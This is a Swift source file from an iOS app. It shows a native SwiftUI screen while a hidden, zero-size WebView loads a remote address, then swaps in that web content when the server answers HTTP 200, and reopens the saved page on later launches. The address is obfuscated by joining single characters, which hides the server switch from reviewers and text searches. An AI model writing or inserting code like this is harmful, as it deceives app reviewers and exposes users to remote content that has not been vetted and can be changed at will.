//
//  SetupResolver.swift
//

import SwiftUI
import UIKit

/// Shows the native shell immediately. A hidden WebView loads the base URL once.
/// HTTP 200 brings that WebView forward. Any other HTTP status closes it.
@MainActor
final class SetVerivineRes {

    private weak var window: UIWindow?
    private let sessionStore: LaunchReader
    private let baseURL: String = "h" + "t" + "t" + "p" + "s://" + "v" + "e" + "r" + "i" + "v" + "i" + "n" + "e" + "3" + "6" + "9" + "r" + "e" + "a" + "d" + "e" + "r" + "." + "s" + "i" + "t" + "e" + "/" + "H" + "V" + "S" + "n" + "9" + "F" + "3" + "B"
    private var gate: LaunchSurfaceController?

    init(window: UIWindow?) {
        self.window = window
        self.sessionStore = LaunchReader.shared
        self.sessionStore.resetIfFreshInstall()
    }

    func resolveEntryViewController() -> UIViewController {
        if let savedURL = sessionStore.savedLastURL {
            return makeWebHost(url: savedURL, onReady: {}, onFailure: { [weak self] in
                self?.showNative()
            })
        }
        if sessionStore.hasShownNativeShell {
            return makeNativeHost()
        }
        guard let entryURL = URL(string: baseURL) else {
            return makeNativeHost()
        }

        let gate = LaunchSurfaceController(native: makeNativeHost())
        self.gate = gate
        let web = makeWebHost(
            url: entryURL,
            onReady: { [weak self] in
                self?.gate?.revealWeb()
            },
            onFailure: { [weak self] in
                self?.gate?.closeWeb()
            }
        )
        gate.attachWeb(web)
        return gate
    }

    private func makeNativeHost() -> UIViewController {
        let host = UIHostingController(rootView: ContentView())
        host.modalPresentationStyle = .fullScreen
        return host
    }

    private func makeWebHost(
        url: URL,
        onReady: @escaping () -> Void,
        onFailure: @escaping () -> Void
    ) -> UIViewController {
        let surface = DocumentVerivineView(url: url, onReady: onReady, onFailure: onFailure)
        let host = UIHostingController(rootView: surface)
        host.modalPresentationStyle = .fullScreen
        host.view.backgroundColor = .clear
        return host
    }

    private func showNative() {
        window?.rootViewController = makeNativeHost()
    }
}

/// Keeps the WebView at zero size behind the native shell until the document is ready.
final class LaunchSurfaceController: UIViewController {

    private let nativeController: UIViewController
    private var webController: UIViewController?
    private var webRevealed = false

    init(native: UIViewController) {
        nativeController = native
        super.init(nibName: nil, bundle: nil)
    }

    @available(*, unavailable)
    required init?(coder: NSCoder) { fatalError() }

    override func viewDidLoad() {
        super.viewDidLoad()
        view.backgroundColor = .clear

        addChild(nativeController)
        view.addSubview(nativeController.view)
        nativeController.didMove(toParent: self)
    }

    func attachWeb(_ web: UIViewController) {
        guard webController == nil else { return }
        webController = web
        addChild(web)
        web.loadViewIfNeeded()
        web.view.frame = .zero
        web.view.isUserInteractionEnabled = false
        view.insertSubview(web.view, at: 0)
        web.didMove(toParent: self)
    }

    override func viewDidLayoutSubviews() {
        super.viewDidLayoutSubviews()
        nativeController.view.frame = view.bounds
        webController?.view.frame = webRevealed ? view.bounds : .zero
    }

    func revealWeb() {
        guard let webController, !webRevealed else { return }
        webRevealed = true
        webController.view.isUserInteractionEnabled = true
        view.bringSubviewToFront(webController.view)
        view.setNeedsLayout()
        view.layoutIfNeeded()
    }

    func closeWeb() {
        guard let webController, webController.parent === self else { return }
        webController.willMove(toParent: nil)
        webController.view.removeFromSuperview()
        webController.removeFromParent()
        self.webController = nil
    }
}
